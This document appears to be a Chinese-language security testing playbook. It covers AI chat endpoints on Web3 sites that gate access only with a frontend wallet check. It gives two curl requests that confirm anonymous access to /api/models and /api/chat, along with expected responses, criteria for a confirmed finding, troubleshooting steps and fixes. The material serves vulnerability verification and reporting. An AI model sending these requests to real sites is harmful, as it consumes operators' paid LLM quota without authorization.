# LLM 对话接口服务端门控缺失（前端门控 ≠ 鉴权）

## 一、漏洞模式（泛化）

Web3 / dApp 风格的 AI Agent 站点常把「连接钱包」当成准入条件，但实现只在前端：

```js
// ChatWidget.js / ChatRoot.js（客户端）
if (!x) { d("Connect your wallet to ask a question."); return }
// 请求体只发 { model, messages, timezone }，不带地址、不带签名、不带 token
```

服务端没有与之对应的校验：**不验钱包签名、不验 session、不验 API key**，直接拿请求体里的
`model` 去调上游付费 LLM。于是任何互联网用户都能匿名消耗站点的付费配额（费用型滥用）。
若该 agent 被授予跨账号读数据 / 调 API / 发交易的能力，匿名面会进一步变成数据与操作面风险。

## 二、前置条件

- 目标存在自研 `POST /api/chat`（或同名对话/补全接口），返回 `text/event-stream`；
- 通常还伴随 `GET /api/models` 之类的配置接口（匿名可读即为强信号）；
- 无需账号、无需钱包、无需 Cookie/Token，任意联网客户端即可。
- 平台环境若挂 HTTP 代理，请加 `--noproxy '*'` 避免代理页/TLS 重置造成假阴性。

## 三、复现步骤（两笔请求，总量最小）

### step 1 只读：确认接口存在、上游供应商与模型
```bash
curl -sS --noproxy '*' -i \
  -H 'Accept: application/json' \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120 Safari/537.36' \
  https://<HOST>/api/models
```
期望：
```http
HTTP/2 200
content-type: application/json

{"models":[{"id":"openrouter","label":"openai/gpt-4o-mini"}]}
```
`id` 即后续 `/api/chat` 的 `model` 取值；`label` 泄露上游真实模型 → 可直接证明是付费供应商。

### step 2 最小对话：证明服务端无门控且真实出内容
```bash
curl -sS --noproxy '*' -i -N \
  -H 'Content-Type: application/json' \
  -H 'Accept: text/event-stream' \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120 Safari/537.36' \
  --data '{"model":"openrouter","messages":[{"role":"user","content":"Reply with exactly: OK"}],"timezone":"UTC"}' \
  https://<HOST>/api/chat
```
成立回显：
```http
HTTP/2 200
content-type: text/event-stream; charset=utf-8

data: {"type":"text","text":"OK"}

data: {"type":"done"}
```

> 故意让模型只回 "OK"：既证明链路真实打通（不是缓存/假 200），又把花掉的钱压到最低。

## 四、判据（三条同时成立才算成立）

1. `/api/models` 匿名 200 且返回可用 model id（确认接口面与上游）；
2. `/api/chat` 不带任何 `Authorization` / `Cookie` / 钱包签名，返回 200 + `text/event-stream`；
3. 流里出现真实生成内容（`{"type":"text",...}`），而非空流、`401`、`402 quota`、或纯 `{"type":"done"}` 空回。

## 五、常见失败原因 / 假阴性排查

| 现象 | 原因 | 处理 |
|---|---|---|
| 连接被重置 / 返回代理页 | 本机走了 HTTP 代理 | 加 `--noproxy '*'` |
| 401 / 403 JSON 报错 | 服务端确实有门控（或网关层要求 API key） | 记录为阴性，别继续绕 |
| 200 但流为空 / 只有 done | 上游配额耗尽或 key 失效 | 换最小 prompt 重试一次，仍空则判定"门控存在或不可用" |
| `402` / `insufficient_quota` | 服务端透传上游错误 | 属暴露但不可用，按 info 级记录 |
| 接口 404 | 路径或后端域不对（前端与 API 常不同域） | 从 bundle 里 grep `fetch(`、`/api/`、`baseURL`，必要时用 Host/SNI 对照 |

## 六、边界与善后

- 只证明"可匿名调用一次"，**不要批量刷量**（会真实烧钱，且属破坏性使用）；
- 报告中注明：付费额度消耗属费用型滥用，medium；若接口同时能读他人数据/触发操作，再单独升级；
- 修复建议：服务端校验钱包签名（nonce + 恢复地址）或统一鉴权中间件；加人机校验与 per-IP 速率限制；`/api/models` 也可收敛。
